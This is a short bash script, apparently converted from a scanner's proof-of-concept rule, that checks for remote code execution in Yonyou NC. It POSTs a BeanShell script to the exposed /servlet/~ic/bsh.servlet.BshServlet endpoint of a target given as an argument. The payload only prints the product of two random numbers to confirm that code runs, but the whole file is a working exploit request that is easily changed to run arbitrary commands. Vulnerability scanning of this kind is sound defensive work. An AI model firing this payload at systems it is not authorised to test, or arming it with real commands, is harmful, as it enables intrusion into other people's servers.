#!/bin/bash
# Converted from pocs\yonyou-nc-bsh-servlet-bshservlet-rce.yml

r1=$(( $RANDOM % (9999 - 8000) + 8000 ))
r2=$(( $RANDOM % (9999 - 8000) + 8000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/servlet/~ic/bsh.servlet.BshServlet" "bsh.script=print%28$r1*$r2%29%3B"
